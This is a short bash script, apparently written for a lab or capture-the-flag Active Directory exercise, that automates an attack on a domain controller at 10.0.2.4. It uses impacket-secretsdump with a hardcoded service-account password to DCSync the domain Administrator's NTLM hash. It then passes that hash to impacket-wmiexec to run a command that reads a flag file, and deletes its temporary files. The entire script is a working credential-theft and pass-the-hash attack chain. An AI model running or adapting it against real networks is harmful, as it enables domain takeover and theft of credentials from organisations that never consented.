#!/bin/bash
cd /tmp || exit 1
rm -f dc_admin.txt flagda.txt
impacket-secretsdump 'lab.local/svc_sql:Summer2026!'@10.0.2.4 -just-dc-user Administrator > dc_admin.txt 2>&1
if grep -q 'Administrator:500' dc_admin.txt; then echo "DCSYNC_OK"; else echo "DCSYNC_FAIL"; tail -6 dc_admin.txt; exit 1; fi
HASH=$(grep -oE 'Administrator:500:[^:]*:[0-9a-f]{32}' dc_admin.txt | awk -F: '{print $4}')
echo "hash_len=${#HASH}"
impacket-wmiexec -hashes ":$HASH" LAB/Administrator@10.0.2.4 'cmd /c type C:\Users\Administrator\Desktop\flag_da.txt' > flagda.txt 2>&1
FLAG=$(grep -o 'FLAG{[^}]*}' flagda.txt | head -1)
if [ -n "$FLAG" ]; then echo "WMIEXEC_FLAG=$FLAG"; else echo "WMIEXEC_NO_FLAG"; tail -8 flagda.txt; fi
rm -f dc_admin.txt flagda.txt
